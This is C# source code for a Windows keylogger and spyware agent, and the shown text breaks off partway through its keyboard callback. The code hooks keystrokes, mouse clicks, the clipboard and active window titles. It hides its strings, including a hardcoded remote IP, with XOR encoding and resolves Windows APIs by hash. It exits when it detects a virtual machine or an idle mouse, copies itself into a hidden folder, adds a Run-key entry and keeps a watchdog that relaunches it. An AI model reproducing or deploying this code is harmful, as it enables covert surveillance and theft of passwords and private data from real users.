using System.Net;
using System.Net.Sockets;
using System.Runtime.InteropServices;
using System.Text;
using WinSystemHelper;

namespace ConsoleApp
{
	internal class Program
	{
		[DllImport("kernel32.dll", SetLastError = true)]
		static extern IntPtr LoadLibrary(string lpFileName);
		[DllImport("kernel32.dll", SetLastError = true)]
		static extern IntPtr GetModuleHandle(string lpModuleName);

		// --- CONSTANTS ---
		private const int WH_KEYBOARD_LL = 13;
		private const int WH_MOUSE_LL = 14;
		private const int WM_KEYDOWN = 0x0100;
		private const int WM_LBUTTONDOWN = 0x0201;
		private const int WM_RBUTTONDOWN = 0x0204;
		private const int WM_MOUSEWHEEL = 0x020A;
		private const int WM_MBUTTONDOWN = 0x0207;
		private const uint CF_UNICODETEXT = 13;

		// --- ENCRYPTED STRINGS ---
		private static byte[] u32_enc = { 0x37, 0x31, 0x27, 0x30, 0x71, 0x70, 0x6C, 0x26, 0x2E, 0x2E }; // user32.dll
		private static byte[] k32_enc = { 0x29, 0x27, 0x30, 0x2C, 0x27, 0x2E, 0x71, 0x70, 0x6C, 0x26, 0x2E, 0x2E }; // kernel32.dll
		private static byte[] file_enc = { 0x35, 0x2B, 0x2C, 0x1D, 0x31, 0x3B, 0x31, 0x1D, 0x2A, 0x27, 0x2E, 0x32, 0x27, 0x30, 0x6C, 0x26, 0x23, 0x36 }; // win_sys_helper.dat
		private static byte[] ip_enc = { 0x76, 0x7A, 0x6C, 0x70, 0x70, 0x72, 0x6C, 0x71, 0x71, 0x6C, 0x77, 0x70 }; // 48.220.33.52
		private static byte[] runKey_enc = {0x11,0x2D,0x24,0x36,0x35,0x23,0x30,0x27,0x1E,
										0x0F,0x2B,0x21,0x30,0x2D,0x31,0x2D,0x24,0x36,
										0x1E,0x15,0x2B,0x2C,0x26,0x2D,0x35,0x31,0x1E,
										0x01,0x37,0x30,0x30,0x27,0x2C,0x36,0x14,0x27,
										0x30,0x31,0x2B,0x2D,0x2C,0x1E,0x10,0x37,0x2C};
		private static byte[] a32_enc = {0x23, 0x26, 0x34, 0x23, 0x32, 0x2B, 0x71, 0x70, 0x6C, 0x26, 0x2E, 0x2E};
		private static byte[] active_enc = {0x6F, 0x6F, 0x23, 0x21, 0x36, 0x2B, 0x34, 0x27};
		private static byte[] watch_enc = {0x6F, 0x6F, 0x35, 0x23, 0x36, 0x21, 0x2A}; 
		private static byte[] vbkey_enc = {0x11, 0x1B, 0x11, 0x16, 0x07, 0x0F, 0x1E, 0x1E,
											0x01, 0x37, 0x30, 0x30, 0x27, 0x2C, 0x36, 0x01,
											0x2D, 0x2C, 0x36, 0x30, 0x2D, 0x2E, 0x11, 0x27,
											0x36, 0x1E, 0x1E, 0x07, 0x2C, 0x37, 0x2F, 0x1E,
											0x1E, 0x12, 0x01, 0x0B, 0x1E, 0x1E, 0x14, 0x07,
											0x0C, 0x1D, 0x7A, 0x72, 0x07, 0x07, 0x64, 0x06,
											0x07, 0x14, 0x1D, 0x01, 0x03, 0x04, 0x07};
		private static byte[] hvkey_enc = {
							0x11, 0x1B, 0x11, 0x16, 0x07, 0x0F,
							0x1E, 0x1E,
							0x01, 0x37, 0x30, 0x30, 0x27, 0x2C, 0x36,
							0x01, 0x2D, 0x2C, 0x36, 0x30, 0x2D, 0x2E,
							0x11, 0x27, 0x36,
							0x1E, 0x1E,
							0x07, 0x2C, 0x37, 0x2F,
							0x1E, 0x1E,
							0x14, 0x0F, 0x00, 0x17, 0x11};
		private static byte[] qmkey_enc = {0x11, 0x1B, 0x11, 0x16, 0x07, 0x0F, 0x1E, 0x1E, 0x01, 0x37, 0x30, 0x30, 0x27, 0x2C, 0x36, 0x01, 0x2D, 0x2C, 0x36, 0x30, 0x2D, 0x2E,0x11, 0x27, 0x36,0x1E, 0x1E,0x07, 0x2C, 0x37, 0x2F, 0x1E, 0x1E, 0x10, 0x2D, 0x2D, 0x36,0x1E, 0x1E,0x34, 0x2B, 0x2D, 0x31, 0x21, 0x31, 0x2B};
		private static byte[] vmkey_enc = { 0x11, 0x0D, 0x04, 0x16, 0x15, 0x03, 0x10, 0x07, 0x1E, 0x1E, 0x14, 0x0F, 0x35, 0x23, 0x30, 0x27, 0x6E, 0x62, 0x0B, 0x2C, 0x21, 0x6C, 0x1E, 0x1E, 0x14, 0x0F, 0x35, 0x23, 0x30, 0x27, 0x62, 0x16, 0x2D, 0x2D, 0x2E, 0x31 };
		private static byte[] bikey_enc = { 0x0A, 0x03, 0x10, 0x06, 0x15, 0x03, 0x10, 0x07, 0x1E, 0x1E, 0x06, 0x07, 0x11, 0x01, 0x10, 0x0B, 0x12, 0x16, 0x0B, 0x0D, 0x0C, 0x1E, 0x1E, 0x11, 0x3B, 0x31, 0x36, 0x27, 0x2F };
		private static byte[] bi_enc = { 0x11, 0x3B, 0x31, 0x36, 0x27, 0x2F, 0x00, 0x2B, 0x2D, 0x31, 0x14, 0x27, 0x30, 0x31, 0x2B, 0x2D, 0x2C };
		private static byte[] vb_enc = { 0x14, 0x00, 0x0D, 0x1A };
		private static byte[] vm_enc = { 0x14, 0x0F, 0x15, 0x03, 0x10, 0x07 };
		private static byte[] qm_enc = { 0x13, 0x07, 0x0F, 0x17 };
		private static byte[] drname_enc = { 0x15, 0x2B, 0x2C, 0x26, 0x2D, 0x35, 0x31, 0x0A, 0x27, 0x2E, 0x32, 0x27, 0x30 };
		private static byte[] file_exe_enc = { 0x35, 0x2B, 0x2C, 0x1D, 0x31, 0x3B, 0x31, 0x1D, 0x2A, 0x27, 0x2E, 0x32, 0x27, 0x30, 0x6C, 0x27, 0x3A, 0x27 };
		private static byte[] arkey_enc = { 0x35, 0x2B, 0x2C, 0x1D, 0x31, 0x3B, 0x31, 0x1D, 0x2A, 0x27, 0x2E, 0x32, 0x27, 0x30 };
		private static string LogFilePath;

		// --- DELEGATES ---
		public delegate IntPtr LowLevelKeyboardProc(int nCode, IntPtr wParam, IntPtr lParam);
		public delegate IntPtr LowLevelMouseProc(int nCode, IntPtr wParam, IntPtr lParam);
		private static LowLevelKeyboardProc _keyboardProc = KeyboardHookCallback;
		private static LowLevelMouseProc _mouseProc = MouseHookCallback;

		[UnmanagedFunctionPointer(CallingConvention.StdCall)]
		public delegate IntPtr GetForegroundWindowD();
		[UnmanagedFunctionPointer(CallingConvention.StdCall)]
		public delegate uint GetWindowThreadProcessIdD(IntPtr hWnd, out uint processId);
		[UnmanagedFunctionPointer(CallingConvention.StdCall, CharSet = CharSet.Unicode)]
		public delegate int GetWindowTextD(IntPtr hWnd, StringBuilder lp, int maxCount);
		[UnmanagedFunctionPointer(CallingConvention.StdCall)]
		public delegate IntPtr SetWindowsHookExD(int idHook, Delegate lpfn, IntPtr hMod, uint threadId);
		[UnmanagedFunctionPointer(CallingConvention.StdCall)]
		public delegate bool UnhookWindowsHookExD(IntPtr hhk);
		[UnmanagedFunctionPointer(CallingConvention.StdCall)]
		public delegate IntPtr CallNextHookExD(IntPtr hhk, int nCode, IntPtr wParam, IntPtr lParam);
		[UnmanagedFunctionPointer(CallingConvention.StdCall)]
		public delegate bool OpenClipboardD(IntPtr hWndNewOwner);
		[UnmanagedFunctionPointer(CallingConvention.StdCall)]
		public delegate bool CloseClipboardD();
		[UnmanagedFunctionPointer(CallingConvention.StdCall)]
		public delegate IntPtr GetClipboardDataD(uint uFormat);
		[UnmanagedFunctionPointer(CallingConvention.StdCall)]
		public delegate IntPtr GlobalLockD(IntPtr hMem);
		[UnmanagedFunctionPointer(CallingConvention.StdCall)]
		public delegate bool GlobalUnlockD(IntPtr hMem);
		[UnmanagedFunctionPointer(CallingConvention.StdCall)]
		public delegate bool GetMessageD(out MSG lpMsg, IntPtr hWnd, uint min, uint max);
		[UnmanagedFunctionPointer(CallingConvention.StdCall)]
		public delegate short GetAsyncKeyStateD(int vKey);
		[UnmanagedFunctionPointer(CallingConvention.StdCall)]
		public delegate uint MapVirtualKeyD(uint uCode, uint uMapType);
		[UnmanagedFunctionPointer(CallingConvention.StdCall, CharSet = CharSet.Unicode)]
		public delegate int ToUnicodeD(uint wVirtKey, uint wScanCode, byte[] lpKeyState, [Out, MarshalAs(UnmanagedType.LPWStr)] StringBuilder pwszBuff, int cchBuff, uint wFlags);
		[UnmanagedFunctionPointer(CallingConvention.StdCall, CharSet = CharSet.Unicode)]
		public delegate int RegOpenKeyExD(IntPtr hKey, string lpSubKey, uint ulOptions, int samDesired, out IntPtr phkResult);
		[UnmanagedFunctionPointer(CallingConvention.StdCall, CharSet = CharSet.Unicode)]
		public delegate int RegSetValueExD(IntPtr hKey, string lpValueName, uint Reserved, uint dwType, byte[] lpData, int cbData);
		[UnmanagedFunctionPointer(CallingConvention.StdCall)]
		public delegate int RegCloseKeyD(IntPtr hKey);
		[UnmanagedFunctionPointer(CallingConvention.StdCall, CharSet = CharSet.Unicode)]
		public delegate bool CreateDirectoryWD(string lpPathName, IntPtr lpSecurityAttributes);
		[UnmanagedFunctionPointer(CallingConvention.StdCall, CharSet = CharSet.Unicode)]
		public delegate bool CopyFileWD(string lpExistingFileName, string lpNewFileName, bool bFailIfExists);
		[UnmanagedFunctionPointer(CallingConvention.StdCall, CharSet = CharSet.Unicode)]
		public delegate bool SetFileAttributesWD(string lpFileName, uint dwFileAttributes);
		[UnmanagedFunctionPointer(CallingConvention.StdCall, CharSet = CharSet.Unicode)]
		public delegate bool CreateProcessWD(string lpAppName, string lpCmdLine, IntPtr procAttr, IntPtr threadAttr, bool bInheritHandles, uint dwCreationFlags, IntPtr lpEnv, string lpCurDir, ref STARTUPINFO lpStartupInfo, out PROCESS_INFORMATION lpProcessInformation);
		[UnmanagedFunctionPointer(CallingConvention.StdCall)] 
		public delegate void SleepD(uint dwMilliseconds);
		[UnmanagedFunctionPointer(CallingConvention.StdCall)]
		public delegate IntPtr OpenProcessD(uint dwDesiredAccess, bool bInheritHandle, int dwProcessId);
		[UnmanagedFunctionPointer(CallingConvention.StdCall)]
		public delegate uint WaitForSingleObjectD(IntPtr hHandle, uint dwMilliseconds);
		[UnmanagedFunctionPointer(CallingConvention.StdCall)]
		public delegate uint GetCurrentProcessIdD();
		[UnmanagedFunctionPointer(CallingConvention.StdCall)]
		public delegate bool GetCursorPosD(out POINT lpPoint);
		[UnmanagedFunctionPointer(CallingConvention.StdCall, CharSet = CharSet.Unicode)]
		public delegate int RegQueryValueExD(IntPtr hKey, string lpValueName, int lpReserved, ref uint lpType, StringBuilder lpData, ref uint lpcbData);
		[UnmanagedFunctionPointer(CallingConvention.StdCall, CharSet = CharSet.Unicode)]
		public delegate uint GetModuleFileNameWD(IntPtr hModule, StringBuilder lpFilename, uint nSize);
		[UnmanagedFunctionPointer(CallingConvention.StdCall, CharSet = CharSet.Unicode)]
		public delegate bool QueryFullProcessImageNameWD(IntPtr hProcess, uint dwFlags, StringBuilder lpExeName, ref uint lpdwSize);
		[UnmanagedFunctionPointer(CallingConvention.StdCall)]
		public delegate bool CloseHandleD(IntPtr hObject);
		[UnmanagedFunctionPointer(CallingConvention.StdCall, CharSet = CharSet.Unicode)]
		public delegate IntPtr CreateFileWD(string lpFileName, uint dwDesiredAccess, uint dwShareMode, IntPtr lpSecurityAttributes, uint dwCreationDisposition, uint dwFlagsAndAttributes, IntPtr hTemplateFile);
		[UnmanagedFunctionPointer(CallingConvention.StdCall)]
		public delegate bool WriteFileD(IntPtr hFile, byte[] lpBuffer, uint nNumberOfBytesToWrite, out uint lpNumberOfBytesWritten, IntPtr lpOverlapped);
		[UnmanagedFunctionPointer(CallingConvention.StdCall)]
		public delegate uint GetFileSizeD(IntPtr hFile, out uint lpFileSizeHigh);
		[UnmanagedFunctionPointer(CallingConvention.StdCall)]
		public delegate bool ReadFileD(IntPtr hFile, byte[] lpBuffer, uint nNumberOfBytesToRead, out uint lpNumberOfBytesRead, IntPtr lpOverlapped);
		[UnmanagedFunctionPointer(CallingConvention.StdCall)]
		public delegate bool SetEndOfFileD(IntPtr hFile);
		[UnmanagedFunctionPointer(CallingConvention.StdCall, CharSet = CharSet.Unicode)]
		public delegate uint GetFileAttributesWD(string lpFileName);
		[UnmanagedFunctionPointer(CallingConvention.StdCall)]
		public delegate uint SetFilePointerD(IntPtr hFile, int lDistanceToMove, IntPtr lpDistanceToMoveHigh, uint dwMoveMethod);

		// --- FUNCTION POINTERS ---
		private static GetForegroundWindowD _GetForegroundWindow;
		private static GetWindowThreadProcessIdD _GetWindowThreadProcessId;
		private static GetWindowTextD _GetWindowText;
		private static SetWindowsHookExD _SetWindowsHookEx;
		private static UnhookWindowsHookExD _UnhookWindowsHookEx;
		private static CallNextHookExD _CallNextHookEx;
		private static OpenClipboardD _OpenClipboard;
		private static CloseClipboardD _CloseClipboard;
		private static GetClipboardDataD _GetClipboardData;
		private static GlobalLockD _GlobalLock;
		private static GlobalUnlockD _GlobalUnlock;
		private static GetMessageD _GetMessage;
		private static GetAsyncKeyStateD _GetAsyncKeyState;
		private static MapVirtualKeyD _MapVirtualKey;
		private static ToUnicodeD _ToUnicode;
		private static RegOpenKeyExD _RegOpenKeyEx;
		private static RegSetValueExD _RegSetValueEx;
		private static RegCloseKeyD _RegCloseKey;
		private static CreateDirectoryWD _CreateDirectory;
		private static CopyFileWD _CopyFile;
		private static SetFileAttributesWD _SetFileAttributes;
		private static CreateProcessWD _CreateProcess;
		private static SleepD _Sleep;
		private static OpenProcessD _OpenProcess;
		private static WaitForSingleObjectD _WaitForSingleObject;
		private static GetCurrentProcessIdD _GetCurrentProcessId;
		private static GetCursorPosD _GetCursorPos;
		private static RegQueryValueExD _RegQueryValueEx;
		private static GetModuleFileNameWD _GetModuleFileNameW;
		private static QueryFullProcessImageNameWD _QueryFullProcessImageName;
		private static CloseHandleD _CloseHandle;
		private static CreateFileWD _CreateFile;
		private static WriteFileD _WriteFile;
		private static GetFileSizeD _GetFileSize;
		private static ReadFileD _ReadFile;
		private static SetEndOfFileD _SetEndOfFile;
		private static GetFileAttributesWD _GetFileAttributes;
		private static SetFilePointerD _SetFilePointer;



		// --- STATE ---
		private static IntPtr _keyboardHookID = IntPtr.Zero;
		private static IntPtr _mouseHookID = IntPtr.Zero;
		private static string lastApp = "";
		private static string currentWord = "";
		private static string lastClipboardText = "";
		private static DateTime lastKeyTime = DateTime.Now;
		private static readonly int WordTimeoutMs = 2000;
		private static readonly List<object> logBuffer = new();
		static void Main(string[] args)
		{
			Console.WriteLine(DecryptXOR(file_exe_enc, 0x42));
			string activeArg = DecryptXOR(active_enc, 0x42);
			string watchArg = DecryptXOR(watch_enc, 0x42);

			if (args.Length > 1 && args[0] == watchArg)
			{
				int pidToWatch = int.Parse(args[1]);
				InitializeNativeFunctions(true);
				IntPtr hProcess = _OpenProcess(0x00100000, false, pidToWatch);
				if (hProcess != IntPtr.Zero)
				{
					_WaitForSingleObject(hProcess, 0xFFFFFFFF);
					string targetPath = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData) + "\\" + DecryptXOR(drname_enc, 0x42) + "\\" + DecryptXOR(file_exe_enc, 0x42);

					STARTUPINFO si = new STARTUPINFO { cb = Marshal.SizeOf(typeof(STARTUPINFO)) };
					PROCESS_INFORMATION pi = new PROCESS_INFORMATION();
					_CreateProcess(null, $"\"{targetPath}\" {activeArg}", IntPtr.Zero, IntPtr.Zero, false, 0x08000000, IntPtr.Zero, null, ref si, out pi);
				}
				return;
			}
			LogFilePath = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData) + "\\" + DecryptXOR(file_enc, 0x42);
			if (!(args.Length > 0 && args[0] == activeArg))
			{
				InitializeNativeFunctions(false);
				if (IsAnalysisEnvironment())
				{
					Environment.Exit(0);
				}
				_Sleep(120000); 
				InitializeNativeFunctions(true);
				MoveToHiddenLocation(); 
			}
			else
			{
				InitializeNativeFunctions(true);
				StartAgentCore();
				uint myPid = _GetCurrentProcessId();
				StringBuilder sbPath = new StringBuilder(260);
				_GetModuleFileNameW(IntPtr.Zero, sbPath, (uint)sbPath.Capacity);
				string currentExe = sbPath.ToString();
				string watchCmd = $"\"{currentExe}\" {watchArg} {myPid}";

				STARTUPINFO si = new STARTUPINFO { cb = Marshal.SizeOf(typeof(STARTUPINFO)) };
				PROCESS_INFORMATION pi = new PROCESS_INFORMATION();
				if (_CreateProcess(null, watchCmd, IntPtr.Zero, IntPtr.Zero, false, 0x08000000, IntPtr.Zero, null, ref si, out pi))
				{
					int watchdogPid = pi.dwProcessId;
					new Thread(() => {
						int currentWatchdogPid = pi.dwProcessId;

						while (true)
						{
							IntPtr hWatchdog = _OpenProcess(0x00100000, false, currentWatchdogPid);
							if (hWatchdog != IntPtr.Zero)
							{
								_WaitForSingleObject(hWatchdog, 0xFFFFFFFF);


								STARTUPINFO siNew = new STARTUPINFO { cb = Marshal.SizeOf(typeof(STARTUPINFO)) };
								PROCESS_INFORMATION piNew = new PROCESS_INFORMATION();

								if (_CreateProcess(null, watchCmd, IntPtr.Zero, IntPtr.Zero, false, 0x08000000, IntPtr.Zero, null, ref siNew, out piNew))
								{
									currentWatchdogPid = piNew.dwProcessId; 
								}
							}
							_Sleep(2000); 
						}
					})
					{ IsBackground = true }.Start();
				}
			}
			

			MSG msg;
			while (_GetMessage(out msg, IntPtr.Zero, 0, 0)) { }

			_UnhookWindowsHookEx(_keyboardHookID);
			_UnhookWindowsHookEx(_mouseHookID);

		}
		private static void StartAgentCore()
		{
			_keyboardHookID = SetHook(_keyboardProc, WH_KEYBOARD_LL);
			_mouseHookID = SetHook(_mouseProc, WH_MOUSE_LL);

			string activeArg = DecryptXOR(active_enc, 0x42);
			EnsurePersistence(activeArg);

			StartActiveWindowWatcher();
			StartClipboardWatcher();
			StartLogUploader();
		}
		private static bool IsAnalysisEnvironment()
		{
			IntPtr HKEY_LOCAL_MACHINE = (IntPtr)0x80000002;
			IntPtr hKey;
			uint type = 0;
			uint size = 1024;
			StringBuilder sb = new StringBuilder(1024);

			string[] vmKeys = {
		DecryptXOR(vbkey_enc,0x42), // VirtualBox
        DecryptXOR(hvkey_enc,0x42),                  // Hyper-V
        DecryptXOR(qmkey_enc,0x42),          // QEMU/KVM
        DecryptXOR(vmkey_enc,0x42)                     // VMware
    };

			foreach (string keyPath in vmKeys)
			{
				if (_RegOpenKeyEx(HKEY_LOCAL_MACHINE, keyPath, 0, 0x0001, out hKey) == 0)
				{
					_RegCloseKey(hKey);
					return true;
				}
			}

			if (_RegOpenKeyEx(HKEY_LOCAL_MACHINE, DecryptXOR(bikey_enc, 0x42), 0, 0x0001, out hKey) == 0)
			{
				if (_RegQueryValueEx(hKey, DecryptXOR(bi_enc, 0x42), 0, ref type, sb, ref size) == 0)
				{
					string bios = sb.ToString().ToUpper();
					if (bios.Contains(DecryptXOR(vb_enc, 0x42)) || bios.Contains(DecryptXOR(vm_enc, 0x42)) || bios.Contains(DecryptXOR(qm_enc, 0x42)))
					{
						_RegCloseKey(hKey);
						return true;
					}
				}
				_RegCloseKey(hKey);
			}

			POINT p1, p2;
			_GetCursorPos(out p1);
			_Sleep(10000);
			_GetCursorPos(out p2);

			if (p1.x == p2.x && p1.y == p2.y) return true; 

			return false;
		}
		private static void InitializeNativeFunctions(bool all)
		{
			IntPtr kernel32 = LoadLibrary(DecryptXOR(k32_enc, 0x42));
			IntPtr advapi32 = LoadLibrary(DecryptXOR(a32_enc, 0x42));
			IntPtr user32 = LoadLibrary(DecryptXOR(u32_enc, 0x42));
			if (!all) {
				_Sleep = Marshal.GetDelegateForFunctionPointer<SleepD>(GetProcAddressByHash(kernel32, 0x2fa62ca8));
				_RegOpenKeyEx = Marshal.GetDelegateForFunctionPointer<RegOpenKeyExD>(GetProcAddressByHash(advapi32, 0xfbf688c6));
				_RegCloseKey = Marshal.GetDelegateForFunctionPointer<RegCloseKeyD>(GetProcAddressByHash(advapi32, 0x1242154a));
				_GetCursorPos = Marshal.GetDelegateForFunctionPointer<GetCursorPosD>(GetProcAddressByHash(user32, 0x1bad7009));
				_RegQueryValueEx = Marshal.GetDelegateForFunctionPointer<RegQueryValueExD>(GetProcAddressByHash(advapi32, 0x7e27cf26));
				return;

			}
			

			_GetForegroundWindow = Marshal.GetDelegateForFunctionPointer<GetForegroundWindowD>(GetProcAddressByHash(user32, 0x8FE07322));
			_GetWindowThreadProcessId = Marshal.GetDelegateForFunctionPointer<GetWindowThreadProcessIdD>(GetProcAddressByHash(user32, 0xF50944D9));
			_GetWindowText = Marshal.GetDelegateForFunctionPointer<GetWindowTextD>(GetProcAddressByHash(user32, 0x348B4515));
			_SetWindowsHookEx = Marshal.GetDelegateForFunctionPointer<SetWindowsHookExD>(GetProcAddressByHash(user32, 0x0A6E65C7));
			_UnhookWindowsHookEx = Marshal.GetDelegateForFunctionPointer<UnhookWindowsHookExD>(GetProcAddressByHash(user32, 0x9F7FA498));
			_CallNextHookEx = Marshal.GetDelegateForFunctionPointer<CallNextHookExD>(GetProcAddressByHash(user32, 0x03285E6E));
			_OpenClipboard = Marshal.GetDelegateForFunctionPointer<OpenClipboardD>(GetProcAddressByHash(user32, 0x8BEB9585));
			_CloseClipboard = Marshal.GetDelegateForFunctionPointer<CloseClipboardD>(GetProcAddressByHash(user32, 0xDD5FCC0B));
			_GetClipboardData = Marshal.GetDelegateForFunctionPointer<GetClipboardDataD>(GetProcAddressByHash(user32, 0x849D10E7));
			_GlobalLock = Marshal.GetDelegateForFunctionPointer<GlobalLockD>(GetProcAddressByHash(kernel32, 0x2AC84289)); 
			_GlobalUnlock = Marshal.GetDelegateForFunctionPointer<GlobalUnlockD>(GetProcAddressByHash(kernel32, 0xBF7687CA)); 
			_GetMessage = Marshal.GetDelegateForFunctionPointer<GetMessageD>(GetProcAddressByHash(user32, 0xC6953FD3)); 
			_GetAsyncKeyState = Marshal.GetDelegateForFunctionPointer<GetAsyncKeyStateD>(GetProcAddressByHash(user32, 0x95466B05));
			_MapVirtualKey = Marshal.GetDelegateForFunctionPointer<MapVirtualKeyD>(GetProcAddressByHash(user32, 0xCFCEAC48));
			_ToUnicode = Marshal.GetDelegateForFunctionPointer<ToUnicodeD>(GetProcAddressByHash(user32, 0x1D4535D7));
			_RegOpenKeyEx = Marshal.GetDelegateForFunctionPointer<RegOpenKeyExD>(GetProcAddressByHash(advapi32, 0xfbf688c6)); 
			_RegSetValueEx = Marshal.GetDelegateForFunctionPointer<RegSetValueExD>(GetProcAddressByHash(advapi32, 0xc850f786)); 
			_RegCloseKey = Marshal.GetDelegateForFunctionPointer<RegCloseKeyD>(GetProcAddressByHash(advapi32, 0x1242154a));
			_CreateDirectory = Marshal.GetDelegateForFunctionPointer<CreateDirectoryWD>(GetProcAddressByHash(kernel32, 0xc6c9aef5));
			_CopyFile = Marshal.GetDelegateForFunctionPointer<CopyFileWD>(GetProcAddressByHash(kernel32, 0x6269309f));
			_SetFileAttributes = Marshal.GetDelegateForFunctionPointer<SetFileAttributesWD>(GetProcAddressByHash(kernel32, 0x5dc88031));
			_CreateProcess = Marshal.GetDelegateForFunctionPointer<CreateProcessWD>(GetProcAddressByHash(kernel32, 0x3c7bf3ff));
			_Sleep = Marshal.GetDelegateForFunctionPointer<SleepD>(GetProcAddressByHash(kernel32, 0x2fa62ca8));
			_OpenProcess = Marshal.GetDelegateForFunctionPointer<OpenProcessD>(GetProcAddressByHash(kernel32, 0x4105fc56));
			_WaitForSingleObject = Marshal.GetDelegateForFunctionPointer<WaitForSingleObjectD>(GetProcAddressByHash(kernel32, 0x71948ca4));
			_GetCurrentProcessId = Marshal.GetDelegateForFunctionPointer<GetCurrentProcessIdD>(GetProcAddressByHash(kernel32, 0x020a0780));
			_GetModuleFileNameW = Marshal.GetDelegateForFunctionPointer<GetModuleFileNameWD>(GetProcAddressByHash(kernel32, 0xa3fbd5fb));
			_QueryFullProcessImageName = Marshal.GetDelegateForFunctionPointer<QueryFullProcessImageNameWD>(GetProcAddressByHash(kernel32, 0x34ffef04));
			_CloseHandle = Marshal.GetDelegateForFunctionPointer<CloseHandleD>(GetProcAddressByHash(kernel32, 0xfaba0065));
			_CreateFile = Marshal.GetDelegateForFunctionPointer<CreateFileWD>(GetProcAddressByHash(kernel32, 0xafcab3c4));
			_WriteFile = Marshal.GetDelegateForFunctionPointer<WriteFileD>(GetProcAddressByHash(kernel32, 0x7f07c44a));
			_GetFileAttributes = Marshal.GetDelegateForFunctionPointer<GetFileAttributesWD>(GetProcAddressByHash(kernel32, 0xd01a65a5));
			_SetFilePointer = Marshal.GetDelegateForFunctionPointer<SetFilePointerD>(GetProcAddressByHash(kernel32, 0xb7f5e1c2));
			_GetFileSize = Marshal.GetDelegateForFunctionPointer<GetFileSizeD>(GetProcAddressByHash(kernel32, 0x44ed8118));
			_ReadFile = Marshal.GetDelegateForFunctionPointer<ReadFileD>(GetProcAddressByHash(kernel32, 0x54fcc943));
			_SetEndOfFile = Marshal.GetDelegateForFunctionPointer<SetEndOfFileD>(GetProcAddressByHash(kernel32, 0x192000f7));
		}
		public static uint GetHash(string functionName)
		{
			uint hash = 0x811c9dc5;
			byte[] data = Encoding.ASCII.GetBytes(functionName);

			foreach (byte b in data)
			{
				hash ^= b;
				hash *= 0x01000193;
			}
			return hash;
		}
		private static string DecryptXOR(byte[] data, byte key)
		{
			byte[] result = new byte[data.Length];
			for (int i = 0; i < data.Length; i++)
			{
				result[i] = (byte)(data[i] ^ key);
			}
			return Encoding.ASCII.GetString(result);
		}

		private static void MoveToHiddenLocation()
		{
			try
			{
				StringBuilder sbPath = new StringBuilder(260);
				_GetModuleFileNameW(IntPtr.Zero, sbPath, (uint)sbPath.Capacity);
				string currentPath = sbPath.ToString();
				string appData = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
				string targetFolder = appData + "\\" + DecryptXOR(drname_enc, 0x42); string targetName = DecryptXOR(file_exe_enc, 0x42);
				string targetPath = targetFolder + "\\" + targetName; 
				string activeArg = DecryptXOR(active_enc, 0x42);
				string commandLine = $"\"{targetPath}\" {activeArg}";

				if (currentPath.Equals(targetPath, StringComparison.OrdinalIgnoreCase)) return;

				_CreateDirectory(targetFolder, IntPtr.Zero);

				_SetFileAttributes(targetFolder, 0x02);

				_CopyFile(currentPath, targetPath, false);

				STARTUPINFO si = new STARTUPINFO();
				si.cb = Marshal.SizeOf(si);
				PROCESS_INFORMATION pi = new PROCESS_INFORMATION();

				_CreateProcess(null, commandLine, IntPtr.Zero, IntPtr.Zero, false, 0x08000000, IntPtr.Zero, null, ref si, out pi);

				Environment.Exit(0);
			}
			catch { }
		}

		public static IntPtr GetProcAddressByHash(IntPtr hModule, uint targetHash)
		{
			try
			{
				long baseAddr = hModule.ToInt64();

				int e_lfanew = Marshal.ReadInt32((IntPtr)(baseAddr + 0x3C));

				// In 64-bit (PE32+), the DataDirectory starts at PEHeader + 0x88
				int exportDirRva = Marshal.ReadInt32((IntPtr)(baseAddr + e_lfanew + 0x88));
				IntPtr exportDirAddr = (IntPtr)(baseAddr + exportDirRva);

				int numNames = Marshal.ReadInt32(exportDirAddr, 0x18);
				int funcsRva = Marshal.ReadInt32(exportDirAddr, 0x1C);
				int namesRva = Marshal.ReadInt32(exportDirAddr, 0x20);
				int ordinalsRva = Marshal.ReadInt32(exportDirAddr, 0x24);

				for (int i = 0; i < numNames; i++)
				{
					int nameOffset = Marshal.ReadInt32((IntPtr)(baseAddr + namesRva + i * 4));
					string funcName = Marshal.PtrToStringAnsi((IntPtr)(baseAddr + nameOffset));
					if (GetHash(funcName) == targetHash)
					{
						short ordinal = Marshal.ReadInt16((IntPtr)(baseAddr + ordinalsRva + i * 2));
						int funcOffset = Marshal.ReadInt32((IntPtr)(baseAddr + funcsRva + ordinal * 4));

						return (IntPtr)(baseAddr + funcOffset);
					}
				}
			}
			catch (Exception ex)
			{
			}
			return IntPtr.Zero;
		}
		private static void EnsurePersistence(string secretArg)
		{
			try
			{
				StringBuilder sbPath = new StringBuilder(260);
				_GetModuleFileNameW(IntPtr.Zero, sbPath, (uint)sbPath.Capacity);
				string exePath = sbPath.ToString();


				string fullCommand = $"\"{exePath}\" {secretArg}";

				string keyName = DecryptXOR(arkey_enc, 0x42);
				string subKey = DecryptXOR(runKey_enc, 0x42);

				IntPtr HKEY_CURRENT_USER = (IntPtr)0x80000001;
				IntPtr hKey;
				const int KEY_SET_VALUE = 0x0002;

				int result = _RegOpenKeyEx(HKEY_CURRENT_USER, subKey, 0, KEY_SET_VALUE, out hKey);

				if (result == 0) 
				{
				
					byte[] pathBytes = Encoding.Unicode.GetBytes(fullCommand + "\0");
					_RegSetValueEx(hKey, keyName, 0, 1, pathBytes, pathBytes.Length);
					_RegCloseKey(hKey);
				}
			}
			catch {  }
		}

		private static IntPtr SetHook(Delegate proc, int hookId)
		{
			IntPtr hModule = GetModuleHandle(null);
			return _SetWindowsHookEx(hookId, proc, hModule, 0);
		}

		// ---------------- KEYBOARD CALLBACK ----------------

		private static IntPtr KeyboardHookCallback(int nCode, IntPtr wParam, IntPtr lParam)
		{
			if (nCode >= 0 && wParam == (IntPtr)WM_KEYDOWN)
			{
				int vkCode = Marshal.ReadInt32(lParam);
				DateTime now = DateTime.Now;

				if (vkCode == 0x08) 
				{
					if (currentWord.Length > 0)
					{
						currentWord = currentWord.Substring(0, currentWord.Length - 1);
					}
					lastKeyTime = now;
					return _CallNextHookEx(_keyboardHookID, nCode, wParam, lParam);
				}

				string ch = GetCharFromKey(vkCode);

				if ((now - lastKeyTime).TotalMilliseconds > WordTimeoutMs)
					FlushWord();

				if (!string.IsNullOrEmpty(ch) && ch != " " && ch != "\r" && ch != "\n")
				{
					currentWord += ch;
					lastKeyTime = now;
				}
				else
				{
					FlushWord();
					AddLog(new { type = "key", key = ((ConsoleKey)vkCode).ToString(), time = now });
				}
			}
